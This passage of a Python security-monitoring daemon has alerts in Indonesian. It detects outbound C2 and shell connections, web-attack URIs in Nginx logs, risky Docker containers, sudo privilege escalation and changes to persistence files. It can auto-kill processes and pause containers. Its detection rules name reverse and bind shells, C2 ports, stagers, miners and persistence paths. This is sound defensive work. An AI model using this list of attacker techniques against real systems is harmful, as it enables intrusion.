        if not blk_ip_rule and r_ip_clean in allowed_ips:
            continue

        if pid not in forensics_cache:
            forensics_cache[pid] = collect_pid_forensics(pid) if pid.isdigit() else {}
        f = forensics_cache[pid]
        cmdline = f.get("cmdline", "-")

        reason = ""
        auto_kill = True
        if blk_ip_rule:
            if store:
                store.bump_policy_hit(int(blk_ip_rule["id"]))
            reason = f"Koneksi outbound ke IP Local Blocklist ({r_ip_clean}) — {blk_ip_rule.get('reason') or 'True Positive'}"
            auto_kill = True
        elif is_c2_port:
            reason = f"Koneksi outbound ke port C2/backdoor ({r_port})"
        elif is_strict_shell:
            reason = f"Proses shell ({comm}) membuka koneksi outbound ke IP luar"
        elif is_interpreter:
            # Avoid false-positive auto-kill on legitimate PHP CLI tools (composer/artisan/phpunit) over HTTPS/HTTP
            suspicious_php = bool(PHP_SUSPICIOUS_CMD_RE.search(cmdline)) or (r_port not in PHP_SAFE_OUTBOUND_PORTS)
            if not suspicious_php and PHP_LEGIT_CLI_RE.search(cmdline):
                continue
            if suspicious_php:
                reason = f"Proses {comm} mencurigakan membuka koneksi outbound (port {r_port} / inline stager)"
                auto_kill = True
            else:
                reason = f"Proses {comm} membuka koneksi outbound ke IP luar (port {r_port}) — perlu verifikasi"
                auto_kill = False

        findings.append(
            {
                "reason": reason,
                "auto_kill": auto_kill,
                "local": local,
                "remote": remote,
                "remote_ip": r_ip_clean,
                "dest_hint": reverse_dns_hint(r_ip_clean),
                "comm": comm,
                "pid": pid,
                "user": f.get("user", "-"),
                "ppid": f.get("ppid", "-"),
                "parent_comm": f.get("parent_comm", "-"),
                "cmdline": cmdline,
                "exe": f.get("exe", "-"),
                "cwd": f.get("cwd", "-"),
                "container_name": f.get("container_name", ""),
                "container_ip": f.get("container_ip", ""),
            }
        )
    return findings


def format_network_c2_alert(
    hostname: str,
    c2_sockets: list[dict[str, Any]],
    new_ports: list[int],
    action_status: str = "Alert Only",
    port_owners: dict[int, dict[str, str]] | None = None,
    simulated: bool = False,
) -> str:
    mitigated = ("AUTO-KILLED" in action_status) or ("PAUSED" in action_status)
    badge = "CRITICAL · AUTO-MITIGATED" if mitigated else "HIGH · NETWORK ANOMALY"
    icon = "🛡️" if mitigated else "🌐"
    lines = soc_header(icon, badge, "ALERT KONEKSI C2 / PORT ASING", hostname, simulated=simulated)
    if c2_sockets:
        s0 = c2_sockets[0]
        c_name = s0.get("container_name") or ""
        c_ip = s0.get("container_ip") or ""
        src_origin = (
            f"Docker: {c_name} ({c_ip})"
            if (c_name and c_ip and c_ip != "-")
            else (f"Docker: {c_name}" if c_name else "Host OS")
        )
        user_str = s0.get("user") or "-"
        proc_lbl = f"{s0['comm']} (PID {s0['pid']}, {user_str})" if user_str != "-" else f"{s0['comm']} (PID {s0['pid']})"
        dest_hint = s0.get("dest_hint") or ""
        parent_lbl = (
            f"{s0['parent_comm']} ({s0.get('ppid', '-')})"
            if s0.get("parent_comm") and s0["parent_comm"] != "-"
            else "-"
        )
        box = [
            f"Proses   : {monitor.trunc(proc_lbl, 28)}",
            f"Sumber   : {monitor.trunc(src_origin, 28)}",
            f"Source IP: {monitor.trunc(s0.get('local', '-'), 28)}",
            f"Tujuan   : {monitor.trunc(s0['remote'], 28)}",
            f"Total    : {len(c2_sockets)} koneksi mencurigakan",
            f"Mitigasi : {monitor.trunc(action_status, 28)}",
        ]
        if parent_lbl != "-":
            box.insert(1, f"Induk    : {monitor.trunc(parent_lbl, 28)}")
        lines.extend(
            [
                "<pre>" + html.escape("\n".join(box)) + "</pre>",
                "",
                f"🔍 <b>Indikasi:</b> {html.escape(s0['reason'])}",
            ]
        )
        if dest_hint:
            lines.append(f"🌐 <b>Host Tujuan:</b> <code>{html.escape(monitor.trunc(dest_hint, 80))}</code>")
        cmdline = s0.get("cmdline") or "-"
        if cmdline != "-":
            lines.append(f"💻 <b>Command:</b>\n<code>{html.escape(monitor.trunc(cmdline, 260))}</code>")
        exe = s0.get("exe") or "-"
        cwd = s0.get("cwd") or "-"
        if exe != "-" or cwd != "-":
            lines.append(f"📂 <b>Binary / CWD:</b> <code>{html.escape(monitor.trunc(exe, 80))}</code> | <code>{html.escape(monitor.trunc(cwd, 80))}</code>")
        cmd_lines = [f"sudo ufw deny out to {s0['remote_ip']}"]
        if c_name:
            cmd_lines.append(f"docker logs --tail 30 {c_name}")
        if not mitigated and s0["pid"] != "-":
            cmd_lines.append(f"sudo kill -9 {s0['pid']}")
    else:
        owners = port_owners or {}
        first_p = new_ports[0]
        o0 = owners.get(first_p, {})
        c_name = o0.get("container_name") or ""
        c_ip = o0.get("container_ip") or ""
        src_origin = (
            f"Docker: {c_name} ({c_ip})"
            if (c_name and c_ip and c_ip != "-")
            else (f"Docker: {c_name}" if c_name else "Host OS")
        )
        box = [
            f"Port Baru: {', '.join(str(p) for p in new_ports[:8])}",
            f"Bind     : {monitor.trunc(o0.get('local', '0.0.0.0 (Publik/LAN)'), 26)}",
            f"Proses   : {monitor.trunc(o0.get('comm', '-') + ' (PID ' + o0.get('pid', '-') + ')', 26)}",
            f"Sumber   : {monitor.trunc(src_origin, 26)}",
            "Status   : Tidak ada di baseline",
        ]
        lines.extend(
            [
                "<pre>" + html.escape("\n".join(box)) + "</pre>",
                "",
                "🔍 <b>Indikasi:</b> Terdeteksi port TCP baru mendadak terbuka (potensi bind shell / service asing).",
            ]
        )
        if o0.get("cmdline") and o0["cmdline"] != "-":
            lines.append(f"💻 <b>Command:</b>\n<code>{html.escape(monitor.trunc(o0['cmdline'], 220))}</code>")
        cmd_lines = [f"sudo ss -tlpn | grep :{first_p}"]

    lines.extend(["", "⚡ <b>Tindakan Cepat</b>", "<pre>" + html.escape("\n".join(cmd_lines)) + "</pre>"])
    return "\n".join(lines)


def check_network_c2(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    now_ts = time.time()
    alerted_net: dict[str, float] = {
        k: ts for k, ts in state.get("alerted_net", {}).items() if now_ts - ts < 1800
    }
    store = _get_soc_store()
    policies = get_active_policies(store)
    allowed_ports = {int(r["value"]) for r in (policies.get("ALLOW") or {}).get("port", []) if str(r.get("value", "")).isdigit()}
    allowed_containers = {r["value"] for r in (policies.get("ALLOW") or {}).get("container", [])}

    # 1. Check outbound C2 sockets & Local Blocklist IPs -> forensics ALREADY collected before kill!
    c2_hits = inspect_outbound_c2_sockets(policies=policies, store=store)
    fresh_c2 = [h for h in c2_hits if f"c2:{h['remote']}:{h['pid']}" not in alerted_net]
    if fresh_c2:
        action_status = "Alert Only"
        first_hit = fresh_c2[0]
        first_pid = str(first_hit.get("pid", "-"))
        should_kill = bool(first_hit.get("auto_kill", True))
        cid = soc_engine.generate_case_id()
        bdir = soc_engine.INCIDENTS_DIR / cid
        vol_art: dict[str, Any] = {}
        if not dry_run and first_pid.isdigit():
            try:
                bdir.mkdir(parents=True, exist_ok=True)
                vol_art = soc_engine.capture_volatile_proc_artifacts(first_pid, bdir)
            except Exception:
                vol_art = {}
        if should_kill and cfg["auto_mitigate"] and first_pid.isdigit():
            if not dry_run:
                _, action_status, killed_c = try_kill_process(first_pid)
                if killed_c and not first_hit.get("container_name"):
                    first_hit["container_name"] = killed_c
            else:
                action_status = "Akan AUTO-KILL (dry-run)"
        msg = format_network_c2_alert(cfg["hostname"], fresh_c2, [], action_status=action_status)
        msg = _record_storyline_and_decorate(
            msg,
            dry_run=dry_run,
            case_id=cid,
            bundle_dir=bdir,
            severity="CRITICAL" if should_kill else "HIGH",
            category="C2 OUTBOUND / PORT ASING",
            title=f"Koneksi Outbound C2: {first_hit.get('comm', '-')} -> {first_hit.get('remote', '-')}",
            mitigation_status=action_status,
            source_ip=first_hit.get("local", "").rsplit(":", 1)[0].strip("[]"),
            dest_ip=first_hit.get("remote_ip", ""),
            container_name=first_hit.get("container_name", ""),
            container_ip=first_hit.get("container_ip", ""),
            pid=first_pid,
            user_name=first_hit.get("user", ""),
            cmdline=first_hit.get("cmdline", ""),
            reason=first_hit.get("reason", ""),
            volatile_artifacts=vol_art,
            correlated_logs=soc_engine.correlate_recent_logs(
                container_name=first_hit.get("container_name", ""),
                source_ip=first_hit.get("remote_ip", ""),
                web_containers=cfg.get("web_containers"),
            )
            if not dry_run
            else {},
        )
        dispatch_alert(cfg, state, msg, dry_run=dry_run)
        alerts.append(msg)
        for h in fresh_c2:
            alerted_net[f"c2:{h['remote']}:{h['pid']}"] = now_ts

    # 2. Check new unexpected listening ports against baseline
    curr_ports = get_listening_tcp_ports()
    known_ports = set(state.get("known_listen_ports", []))
    if not state.get("initialized", False) or not known_ports:
        if not dry_run:
            state["known_listen_ports"] = curr_ports
    else:
        new_ports = [
            p for p in curr_ports if p not in known_ports and p not in allowed_ports and f"port:{p}" not in alerted_net
        ]
        if new_ports:
            owners = get_listening_port_owners(new_ports)
            # Filter out ports owned by explicitly allowlisted containers
            unallowed_ports = [
                p for p in new_ports if (owners.get(p, {}).get("container_name") or "") not in allowed_containers
            ]
            if unallowed_ports:
                o0 = owners.get(unallowed_ports[0], {})
                msg = format_network_c2_alert(cfg["hostname"], [], unallowed_ports, port_owners=owners)
                msg = _record_storyline_and_decorate(
                    msg,
                    dry_run=dry_run,
                    severity="HIGH",
                    category="C2 OUTBOUND / PORT ASING",
                    title=f"Port Listening Baru: {', '.join(str(p) for p in unallowed_ports[:5])}",
                    mitigation_status="Alert Only",
                    container_name=o0.get("container_name", ""),
                    container_ip=o0.get("container_ip", ""),
                    pid=o0.get("pid", ""),
                    user_name=o0.get("user", ""),
                    cmdline=o0.get("cmdline", ""),
                    reason=f"Port TCP baru terbuka di luar baseline ({o0.get('local', '0.0.0.0')})",
                )
                dispatch_alert(cfg, state, msg, dry_run=dry_run)
                alerts.append(msg)
                for p in unallowed_ports:
                    alerted_net[f"port:{p}"] = now_ts
        if not dry_run:
            state["known_listen_ports"] = sorted(known_ports | set(curr_ports))

    if not dry_run:
        state["alerted_net"] = alerted_net
    return alerts


# ==============================================================================
# 4. Web Attack Detector (SQLi / React2Shell / Node2Shell / Traversal in Nginx)
# ==============================================================================


def analyze_web_log_lines(lines: list[str]) -> dict[str, dict[str, Any]]:
    """Parse access log lines and group detected web attacks by source IP with method, status & UA."""
    by_ip: dict[str, dict[str, Any]] = {}
    for line in lines:
        m = NGINX_LOG_RE.match(line.strip())
        if not m:
            continue
        ip = m.group("ip")
        method = m.group("method")
        uri = m.group("uri")
        status = m.group("status")
        ua = (m.groupdict().get("ua") or "").strip()
        norm_uri = deobfuscate_command(uri)
        matched_cats = [cat for cat, pat in WEB_ATTACK_PATTERNS if pat.search(norm_uri)]
        if not matched_cats:
            continue
        entry = by_ip.setdefault(
            ip,
            {"hits": 0, "categories": Counter(), "samples": [], "methods": Counter(), "statuses": Counter(), "ua": ""},
        )
        entry["hits"] += 1
        entry["methods"][method] += 1
        entry["statuses"][status] += 1
        if ua and not entry["ua"]:
            entry["ua"] = ua
        for cat in matched_cats:
            entry["categories"][cat] += 1
        sample_entry = f"{method} {uri} [{status}]"
        if len(entry["samples"]) < 3 and sample_entry not in entry["samples"]:
            entry["samples"].append(sample_entry)
    return by_ip


def format_web_attack_alert(
    hostname: str,
    service: str,
    ip: str,
    hits: int,
    categories: dict[str, int],
    samples: list[str],
    service_ip: str = "",
    user_agent: str = "",
    simulated: bool = False,
) -> str:
    top_cats = ", ".join(f"{k} ({v}x)" for k, v in sorted(categories.items(), key=lambda x: -x[1])[:3])
    svc_lbl = f"{service} ({service_ip})" if service_ip and service_ip != "-" else service
    box = [
        f"IP Penyerang: {ip}",
        f"Target      : {monitor.trunc(svc_lbl, 25)}",
        f"Total Hit   : {hits}x (5 menit terakhir)",
        f"Jenis       : {monitor.trunc(top_cats, 25)}",
    ]
    lines = soc_header("🔥", "HIGH · WEB ATTACK", "ALERT SERANGAN WEB (SQLi / RCE)", hostname, simulated=simulated)
    lines.append("<pre>" + html.escape("\n".join(box)) + "</pre>")
    if user_agent:
        lines.append(f"🧭 <b>User-Agent:</b> <code>{html.escape(monitor.trunc(user_agent, 90))}</code>")
    if samples:
        lines.append("")
        lines.append("🎯 <b>Contoh Payload / URI Target</b>")
        for s in samples[:3]:
            lines.append(f"• <code>{html.escape(monitor.trunc(s, 86))}</code>")
    lines.extend(
        [
            "",
            "⚡ <b>Blokir Cepat (UFW / Cloudflare WAF)</b>",
            f"<pre>sudo ufw deny from {html.escape(ip)}</pre>",
        ]
    )
    return "\n".join(lines)


def check_web_attacks(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    now_ts = time.time()
    alerted_web: dict[str, float] = {
        k: ts for k, ts in state.get("alerted_web", {}).items() if now_ts - ts < 900
    }
    store = _get_soc_store()
    policies = get_active_policies(store)
    blocked_ips = {r["value"]: r for r in (policies.get("BLOCK") or {}).get("ip", [])}
    allowed_ips = {r["value"] for r in (policies.get("ALLOW") or {}).get("ip", [])}

    for cname in cfg["web_containers"]:
        out = monitor._run_cmd(["docker", "logs", "--since", "5m", cname], timeout=6)
        if not out:
            continue
        findings = analyze_web_log_lines(out.splitlines())
        if not findings:
            continue
        c_ip = get_container_details(cname).get("ip", "")
        for ip, info in findings.items():
            blk_rule = blocked_ips.get(ip)
            if not blk_rule and ip in allowed_ips:
                continue
            # Alert on >= 2 attack hits, any RCE/SQLi hit, or any Local Blocklist IP immediately
            has_critical = bool(blk_rule) or any(
                k in info["categories"] for k in ("SQL Injection", "RCE / React2Shell / Node2Shell / Stager")
            )
            if not has_critical and info["hits"] < 3:
                continue
            key = f"{cname}:{ip}"
            if key in alerted_web:
                continue
            if blk_rule and store:
                store.bump_policy_hit(int(blk_rule["id"]))
            msg = format_web_attack_alert(
                cfg["hostname"],
                cname,
                ip,
                info["hits"],
                dict(info["categories"]),
                info["samples"],
                service_ip=c_ip,
                user_agent=info.get("ua", ""),
            )
            reason_txt = ", ".join(f"{k} ({v}x)" for k, v in info["categories"].items())
            if blk_rule:
                reason_txt = f"[LOCAL BLOCKLIST] {reason_txt}"
            msg = _record_storyline_and_decorate(
                msg,
                dry_run=dry_run,
                severity="CRITICAL" if has_critical else "HIGH",
                category="WEB ATTACK (SQLi / RCE)",
                title=f"Serangan Web ke {cname} dari {ip} ({info['hits']}x)",
                mitigation_status="Alert Only (WAF/Nginx Log)",
                source_ip=ip,
                container_name=cname,
                container_ip=c_ip,
                cmdline=" | ".join(info["samples"][:2]),
                reason=reason_txt,
            )
            dispatch_alert(cfg, state, msg, dry_run=dry_run)
            alerts.append(msg)
            alerted_web[key] = now_ts

    if not dry_run:
        state["alerted_web"] = alerted_web
    return alerts


# ==============================================================================
# 5. Rogue Docker Container Watcher
# ==============================================================================


def get_running_containers_map() -> dict[str, str]:
    out = monitor._run_cmd(["docker", "ps", "--format", "{{.Names}}\t{{.Image}}"], timeout=8)
    result: dict[str, str] = {}
    for line in out.splitlines():
        parts = line.strip().split("\t", 1)
        if len(parts) == 2:
            result[parts[0]] = parts[1]
    return result


def inspect_container_risk(
    name: str,
    image: str,
    policies: dict[str, dict[str, list[dict[str, Any]]]] | None = None,
    store: soc_engine.SocStore | None = None,
) -> list[str]:
    """Return high-risk indicators for a newly appeared Docker container."""
    risks: list[str] = []
    pol = policies or {"BLOCK": {}, "ALLOW": {}}
    img_low = image.lower()
    for rule in (pol.get("BLOCK") or {}).get("container_image", []):
        rv = str(rule.get("value") or "").lower()
        if rv and (img_low == rv or img_low.startswith(rv + ":") or rv in img_low):
            if store:
                store.bump_policy_hit(int(rule["id"]))
            risks.append(f"image masuk Local Blocklist ({rule.get('value')})")
            break

    for pat in MINER_PATTERNS:
        if pat.search(image) or pat.search(name):
            risks.append("image/nama crypto-miner")
            break
    out = monitor._run_cmd(["docker", "inspect", name], timeout=6)
    if out:
        try:
            info = json.loads(out)[0]
            hc = info.get("HostConfig", {})
            if hc.get("Privileged"):
                risks.append("PRIVILEGED mode")
            for m in info.get("Mounts", []):
                src = m.get("Source", "")
                if src in ("/", "/etc", "/root") or "docker.sock" in src:
                    risks.append(f"mount sensitif ({src})")
        except Exception:
            pass
    return risks


def format_rogue_docker_alert(
    hostname: str,
    new_containers: list[tuple[str, str]],
    paused_list: list[str] | None = None,
    risk_notes: list[str] | None = None,
    details_map: dict[str, dict[str, Any]] | None = None,
    simulated: bool = False,
) -> str:
    paused_list = paused_list or []
    risk_notes = risk_notes or []
    details_map = details_map or {}
    tbl = [f"{'CONTAINER':<15} {'IP DOCKER':<13} IMAGE"]
    for name, img in new_containers[:5]:
        d = details_map.get(name, {})
        cip = d.get("ip") or "-"
        tbl.append(f"{monitor.trunc(name, 15):<15} {monitor.trunc(cip, 13):<13} {monitor.trunc(img, 18)}")
    first_c = new_containers[0][0] if new_containers else "container"
    d0 = details_map.get(first_c, {})
    badge = "CRITICAL · AUTO-PAUSED" if paused_list else "MEDIUM · DOCKER WATCH"
    icon = "🛡️" if paused_list else "🐳"
    lines = soc_header(icon, badge, "ALERT CONTAINER DOCKER BARU", hostname, simulated=simulated)
    lines.extend(
        [
            f"Terdeteksi <b>{len(new_containers)} container baru</b> di luar baseline:",
            "<pre>" + html.escape("\n".join(tbl)) + "</pre>",
        ]
    )
    if d0:
        mode_lbl = "Sementara (--rm, auto-hapus)" if d0.get("auto_remove") else "Permanen"
        lines.append(
            f"📌 <b>Detail ({html.escape(first_c)}):</b> Net <code>{html.escape(str(d0.get('network', '-')))}</code> · Mode <b>{mode_lbl}</b>"
        )
        if d0.get("cmd") and d0["cmd"] != "-":
            lines.append(f"💻 <b>Command:</b>\n<code>{html.escape(monitor.trunc(str(d0['cmd']), 200))}</code>")
        if d0.get("mounts"):
            lines.append(f"📁 <b>Mounts:</b> <code>{html.escape(monitor.trunc(', '.join(d0['mounts'][:2]), 140))}</code>")
    if paused_list:
        lines.extend(
            [
                "",
                f"🧊 <b>Auto-Mitigasi:</b> Container berisiko tinggi (<code>{html.escape(', '.join(paused_list))}</code>) "
                f"telah <b>OTOMATIS DI-PAUSE</b>!",
            ]
        )
        if risk_notes:
            lines.append(f"🔍 <b>Alasan:</b> {html.escape('; '.join(risk_notes[:3]))}")
        lines.extend(
            [
                "",
                "⚡ <b>Hapus Permanen atau Unpause (Jika Sah)</b>",
                f"<pre>docker rm -f {html.escape(first_c)}\ndocker unpause {html.escape(first_c)}</pre>",
            ]
        )
    else:
        lines.extend(
            [
                "",
                "ℹ️ Anda juga akan otomatis dikabari lagi saat container ini berhenti/terhapus.",
                "",
                "⚡ <b>Hentikan &amp; Inspeksi</b>",
                f"<pre>docker stop {html.escape(first_c)}\ndocker inspect {html.escape(first_c)} | head -n 40</pre>",
            ]
        )
    return "\n".join(lines)


def format_docker_removed_alert(
    hostname: str,
    removed_items: list[dict[str, Any]],
    all_were_ephemeral_or_alerted: bool = False,
    simulated: bool = False,
) -> str:
    if all_were_ephemeral_or_alerted:
        icon = "✅"
        badge = "RESOLVED · CONTAINER TERHAPUS"
        title = "CONTAINER BARU TELAH BERHENTI / TERHAPUS"
    else:
        icon = "⚠️"
        badge = "INFO · CONTAINER BERHENTI"
        title = "CONTAINER DOCKER BERHENTI / DIHAPUS"

    lines = soc_header(icon, badge, title, hostname, simulated=simulated)
    tbl = [f"{'CONTAINER':<16} {'IP LAMA':<13} DURASI"]
    for it in removed_items[:5]:
        tbl.append(
            f"{monitor.trunc(str(it.get('name', '-')), 16):<16} "
            f"{monitor.trunc(str(it.get('ip', '-')), 13):<13} "
            f"{monitor.trunc(str(it.get('duration', '-')), 12)}"
        )
    lines.append("<pre>" + html.escape("\n".join(tbl)) + "</pre>")

    it0 = removed_items[0]
    full_names = ", ".join(str(it.get("name", "-")) for it in removed_items[:5])
    lines.append(f"🐳 <b>Container:</b> <code>{html.escape(full_names)}</code>")
    lines.append(f"📦 <b>Image:</b> <code>{html.escape(monitor.trunc(str(it0.get('image', '-')), 70))}</code>")
    if it0.get("cmd") and it0["cmd"] != "-":
        lines.append(f"💻 <b>Command Terakhir:</b>\n<code>{html.escape(monitor.trunc(str(it0['cmd']), 180))}</code>")

    if all_were_ephemeral_or_alerted:
        lines.extend(
            [
                "",
                "✅ <b>Konfirmasi Aman:</b> Container yang sebelumnya terdeteksi baru/sementara sudah <b>berhenti dan tidak lagi berjalan</b> di server.",
            ]
        )
    else:
        cname = str(it0.get("name", "container"))
        lines.extend(
            [
                "",
                "ℹ️ Container di atas sebelumnya termasuk layanan aktif. Jika bukan Anda yang menghentikannya, cek log terakhir:",
                f"<pre>docker ps -a --filter name={html.escape(cname)}\ndocker logs --tail 30 {html.escape(cname)}</pre>",
            ]
        )
    return "\n".join(lines)


def check_docker_rogue(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    curr = get_running_containers_map()
    prev: dict[str, str] = state.get("known_containers", {})
    meta: dict[str, dict[str, Any]] = dict(state.get("container_meta", {}))
    alerted_c: dict[str, dict[str, Any]] = dict(state.get("alerted_containers", {}))
    now_ts = time.time()

    if not state.get("initialized", False) or not prev:
        if not dry_run:
            state["known_containers"] = curr
            for name, img in curr.items():
                meta[name] = {"image": img, "first_seen": now_ts}
            state["container_meta"] = meta
        return []

    alerts: list[str] = []
    store = _get_soc_store()
    policies = get_active_policies(store)
    allowed_containers = {r["value"] for r in (policies.get("ALLOW") or {}).get("container", [])}
    raw_added = [(name, img) for name, img in sorted(curr.items()) if name not in prev]
    added: list[tuple[str, str]] = []
    for name, img in raw_added:
        risks_pre = inspect_container_risk(name, img, policies=policies, store=store)
        if name in allowed_containers and not risks_pre:
            meta[name] = {"image": img, "first_seen": now_ts}
            continue
        added.append((name, img))
    removed = [(name, prev[name]) for name in sorted(prev) if name not in curr]

    # 1. Alert on NEW containers with full Docker IP, --rm mode, command & mounts
    if added:
        paused_list: list[str] = []
        risk_notes: list[str] = []
        details_map: dict[str, dict[str, Any]] = {}
        for name, img in added:
            d = get_container_details(name)
            d["image"] = img
            details_map[name] = d
            meta[name] = {
                "image": img,
                "ip": d.get("ip", "-"),
                "cmd": d.get("cmd", "-"),
                "network": d.get("network", "-"),
                "auto_remove": bool(d.get("auto_remove", False)),
                "first_seen": now_ts,
            }
            alerted_c[name] = dict(meta[name])
            risks = inspect_container_risk(name, img, policies=policies, store=store)
            if risks:
                risk_notes.append(f"{name}: {', '.join(risks)}")
                if cfg["auto_mitigate"] and not dry_run:
                    ok_p, _ = pause_docker_container(name)
                    if ok_p:
                        paused_list.append(name)

        msg = format_rogue_docker_alert(
            cfg["hostname"],
            added,
            paused_list=paused_list,
            risk_notes=risk_notes,
            details_map=details_map,
        )
        c0_name, c0_img = added[0]
        d0 = details_map.get(c0_name, {})
        msg = _record_storyline_and_decorate(
            msg,
            dry_run=dry_run,
            severity="CRITICAL" if paused_list else "MEDIUM",
            category="DOCKER ROGUE",
            title=f"Container Baru: {c0_name} ({c0_img})",
            mitigation_status=f"AUTO-PAUSED ({', '.join(paused_list)})" if paused_list else "Monitored",
            container_name=c0_name,
            container_ip=str(d0.get("ip", "")),
            cmdline=str(d0.get("cmd", "")),
            reason="; ".join(risk_notes) if risk_notes else f"Container baru di luar baseline (mode={'--rm' if d0.get('auto_remove') else 'permanen'})",
        )
        dispatch_alert(cfg, state, msg, dry_run=dry_run)
        alerts.append(msg)

    # 2. Alert when containers STOP / ARE REMOVED so Salman immediately knows it's gone!
    if removed:
        removed_items: list[dict[str, Any]] = []
        all_alerted_or_ephemeral = True
        for name, old_img in removed:
            m = alerted_c.pop(name, None)
            was_alerted = m is not None
            saved = m or meta.pop(name, {}) or {}
            meta.pop(name, None)
            is_ephemeral = bool(saved.get("auto_remove", False))
            if not (was_alerted or is_ephemeral):
                all_alerted_or_ephemeral = False
            first_seen = float(saved.get("first_seen", 0.0))
            dur = format_duration_short(now_ts - first_seen) if first_seen > 0 else "tercatat"
            removed_items.append(
                {
                    "name": name,
                    "image": saved.get("image") or old_img,
                    "ip": saved.get("ip") or "-",
                    "cmd": saved.get("cmd") or "-",
                    "duration": dur,
                    "was_alerted": was_alerted,
                }
            )
        msg_rm = format_docker_removed_alert(
            cfg["hostname"],
            removed_items,
            all_were_ephemeral_or_alerted=all_alerted_or_ephemeral,
        )
        it0 = removed_items[0]
        msg_rm = _record_storyline_and_decorate(
            msg_rm,
            dry_run=dry_run,
            severity="INFO" if all_alerted_or_ephemeral else "MEDIUM",
            category="DOCKER LIFECYCLE",
            title=f"Container Terhapus/Berhenti: {it0.get('name', '-')}",
            mitigation_status="RESOLVED · CONTAINER TERHAPUS" if all_alerted_or_ephemeral else "Container Stopped",
            container_name=str(it0.get("name", "")),
            container_ip=str(it0.get("ip", "")),
            cmdline=str(it0.get("cmd", "")),
            reason=f"Image {it0.get('image', '-')} berhenti setelah {it0.get('duration', '-')}",
        )
        dispatch_alert(cfg, state, msg_rm, dry_run=dry_run)
        alerts.append(msg_rm)

    if not dry_run:
        state["known_containers"] = curr
        state["container_meta"] = {k: v for k, v in meta.items() if k in curr}
        state["alerted_containers"] = {k: v for k, v in alerted_c.items() if k in curr}
    return alerts


# ==============================================================================
# 6. Privilege Escalation & Sudo Abuse Watcher
# ==============================================================================


def analyze_privesc_lines(lines: list[str]) -> list[dict[str, str]]:
    events: list[dict[str, str]] = []
    for line in lines:
        for ev_type, pat in PRIVESC_PATTERNS:
            m = pat.search(line)
            if m:
                gd = m.groupdict()
                m_tty = re.search(r"TTY=([^\s;]+)", line)
                m_rhost = re.search(r"(?:RHOST|from)=?([0-9a-fA-F:.]+)", line)
                events.append(
                    {
                        "type": ev_type,
                        "user": gd.get("user", "-"),
                        "tty": m_tty.group(1) if m_tty else "-",
                        "source_ip": m_rhost.group(1) if m_rhost else "-",
                        "cmd": redact_sensitive_cmdline((gd.get("cmd") or "-").strip()),
                        "raw": redact_sensitive_cmdline(line.strip()[:180]),
                    }
                )
                break
    return events


def format_privesc_alert(hostname: str, events: list[dict[str, str]], simulated: bool = False) -> str:
    ev = events[0]
    box = [
        f"Jenis   : {monitor.trunc(ev['type'], 25)}",
        f"User    : {ev['user']}",
        f"TTY/IP  : {ev.get('tty', '-')} / {ev.get('source_ip', '-')}",
        f"Kejadian: {len(events)}x terdeteksi",
    ]
    lines = soc_header("🔐", "CRITICAL · PRIV-ESC", "ALERT SUDO / PRIVILEGE ESCALATION", hostname, simulated=simulated)
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            f"💻 <b>Command / Detail:</b>\n<code>{html.escape(monitor.trunc(ev['cmd'] if ev['cmd'] != '-' else ev['raw'], 220))}</code>",
            "",
            "⚡ <b>Cek Aktivitas User</b>",
            "<pre>who\nlast -n 10\ngrep -i sudo /var/log/auth.log | tail -n 10</pre>",
        ]
    )
    return "\n".join(lines)


def check_privesc(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    log_path: Path = cfg["auth_log_path"]
    if not log_path.is_file():
        return []
    try:
        st = log_path.stat()
    except OSError:
        return []

    inode, size = st.st_ino, st.st_size
    prev_inode = state.get("auth_privesc_inode")
    prev_offset = int(state.get("auth_privesc_offset", 0))

    if prev_inode is None:
        if not dry_run:
            state["auth_privesc_inode"] = inode
            state["auth_privesc_offset"] = size
        return []

    if prev_inode != inode or size < prev_offset:
        prev_offset = 0
    if size == prev_offset:
        return []

    try:
        with open(log_path, "r", encoding="utf-8", errors="replace") as fh:
            fh.seek(prev_offset)
            new_lines = fh.readlines()
            new_offset = fh.tell()
    except OSError:
        return []

    if not dry_run:
        state["auth_privesc_inode"] = inode
        state["auth_privesc_offset"] = new_offset

    events = analyze_privesc_lines(new_lines)
    if not events:
        return []

    msg = format_privesc_alert(cfg["hostname"], events)
    ev0 = events[0]
    msg = _record_storyline_and_decorate(
        msg,
        dry_run=dry_run,
        severity="CRITICAL",
        category="PRIVILEGE ESCALATION",
        title=f"Priv-Esc: {ev0['type']} ({ev0['user']})",
        mitigation_status="Alert Only",
        source_ip="" if ev0.get("source_ip", "-") == "-" else ev0["source_ip"],
        user_name=ev0["user"],
        cmdline=ev0["cmd"] if ev0["cmd"] != "-" else ev0["raw"],
        reason=f"{len(events)}x percobaan privilege escalation di auth.log",
    )
    dispatch_alert(cfg, state, msg, dry_run=dry_run)
    return [msg]


# ==============================================================================
# 7. Persistence / File Integrity Monitoring (FIM)
# ==============================================================================


def snapshot_persistence_hashes() -> dict[str, str]:
    hashes: dict[str, str] = {}
    targets = [
        ("ssh_authorized_keys", Path.home() / ".ssh" / "authorized_keys"),
        ("bashrc", Path.home() / ".bashrc"),
        ("profile", Path.home() / ".profile"),
        ("etc_passwd", Path("/etc/passwd")),
        ("etc_group", Path("/etc/group")),
        # Self-Defense FIM: detect any tampering on Guardian SOC's own core defense files!
        ("guardian_security_watcher", BASE_DIR / "security_watcher.py"),
        ("guardian_soc_engine", BASE_DIR / "soc_engine.py"),
        ("guardian_soc_daemon", BASE_DIR / "soc_daemon.py"),
        ("guardian_soc_web", BASE_DIR / "soc_web.py"),
        ("guardian_monitor", BASE_DIR / "monitor.py"),
        ("guardian_service_unit", Path.home() / ".config" / "systemd" / "user" / "guardian-soc.service"),
    ]
    for label, path in targets:
        if path.is_file():
            try:
                hashes[label] = sha256_path(path)
            except OSError:
                pass

    cron_out = monitor._run_cmd(["crontab", "-l"], timeout=5)
    hashes["user_crontab"] = sha256_bytes(cron_out.encode("utf-8"))

    for label, dpath in [
        ("systemd_user_units", Path.home() / ".config" / "systemd" / "user"),
        ("etc_cron_d", Path("/etc/cron.d")),
    ]:
        if dpath.is_dir():
            try:
                entries = sorted(f"{p.name}:{p.stat().st_mtime_ns}" for p in dpath.iterdir() if p.exists())
                hashes[label] = sha256_bytes("\n".join(entries).encode("utf-8"))
            except OSError:
                pass

    return hashes


